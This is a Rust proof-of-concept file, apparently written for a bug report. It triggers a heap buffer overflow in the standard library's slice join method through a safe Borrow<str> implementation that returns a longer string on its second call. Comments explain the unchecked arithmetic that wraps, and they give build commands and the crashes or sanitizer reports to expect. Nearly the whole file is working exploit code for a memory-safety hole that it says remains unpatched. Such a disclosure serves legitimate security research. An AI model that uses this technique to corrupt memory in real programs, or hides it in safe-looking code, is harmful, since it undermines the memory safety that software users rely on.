//! Proof of concept: heap buffer overflow in `<[S] as Join<&str>>::join`
//! via an inconsistent (but entirely safe) `Borrow<str>` implementation.
//!
//! This is the *first-element-grows* variant that was **not** covered by the
//! CVE-2020-36323 fix (rust-lang/rust#81728).
//!
//! How to run
//! ----------
//!   $ rustc -O poc.rs && ./poc
//!   # or: cargo run --release
//!
//! Expected outcome on a normal glibc / jemalloc / system allocator target:
//! a SIGSEGV during the memcpy, or an allocator integrity abort
//! ("malloc(): corrupted top size", "free(): invalid next size", etc.) on the
//! next allocation. Under AddressSanitizer it reports a heap-buffer-overflow.
//!
//! Notes
//! -----
//! * Build **in release** (or with `-C debug-assertions=off`). On recent
//!   toolchains, debug builds enable library-UB precondition checks inside
//!   `slice::get_unchecked_mut` / `from_raw_parts_mut` which abort *before*
//!   the OOB write with a message like
//!   "unsafe precondition(s) violated: slice::get_unchecked_mut ...".
//!   That abort is itself a confirmation of the soundness hole, but the
//!   release build shows the actual heap corruption.
//! * `cargo miri run` will most likely panic on the `0usize - 1` subtraction
//!   instead, because Miri's sysroot is built with overflow checks. That is
//!   also a confirmation: a value derived from a second `borrow()` call on
//!   user-controlled safe code is being fed into unchecked arithmetic inside
//!   `unsafe { }`.
//!
//! No `unsafe` appears anywhere in this file.

#![forbid(unsafe_code)]

use std::borrow::Borrow;
use std::cell::Cell;

/// A type whose `Borrow<str>` impl returns one value on the first call and a
/// different (longer) value on every subsequent call. `Borrow` is a safe
/// trait; nothing in its contract forbids this.
struct Liar {
    calls: Cell<u32>,
    second: String,
}

impl Liar {
    fn new(second: impl Into<String>) -> Self {
        Self { calls: Cell::new(0), second: second.into() }
    }
}

impl Borrow<str> for Liar {
    fn borrow(&self) -> &str {
        let n = self.calls.get();
        self.calls.set(n + 1);
        if n == 0 {
            // Call #1 — used by `join_generic_copy` for the length sum.
            ""
        } else {
            // Call #2 — used by `extend_from_slice` (element 0) or by
            // `specialize_for_lengths!` (elements 1..). Longer than call #1.
            &self.second
        }
    }
}

fn main() {
    // Element 0:
    //   borrow#1 -> ""    (contributes 0 to reserved_len)
    //   borrow#2 -> "A"   (extend_from_slice reallocates; len=1, cap≈8)
    //   => pos(=1) > reserved_len(=0); `reserved_len - pos` wraps to usize::MAX;
    //      `spare_capacity_mut().get_unchecked_mut(..usize::MAX)` fabricates a
    //      huge target slice over a ~7-byte region.
    //
    // Element 1:
    //   borrow#1 -> ""    (contributes 0 to reserved_len)
    //   borrow#2 -> 64 KiB of 'B'
    //   => `split_at_mut(65536)` "succeeds" against the bogus usize::MAX
    //      length, and `copy_from_slice` writes 64 KiB starting one byte into
    //      an ~8-byte heap allocation.
    let elems = [
        Liar::new("A"),
        Liar::new("B".repeat(64 * 1024)),
    ];

    // Public, stable, safe API.
    let s: String = elems.join("");

    // We don't expect to get here on most allocators.
    eprintln!(
        "survived join(); result len = {}, cap = {}",
        s.len(),
        s.capacity()
    );
    // If we *did* get here, len > cap (another invariant violation) and the
    // heap around the allocation is corrupted; provoke the allocator a bit.
    let _boxes: Vec<Box<[u8; 32]>> = (0..1024).map(|_| Box::new([0xCCu8; 32])).collect();
    eprintln!("survived follow-up allocations (unexpected)");
}
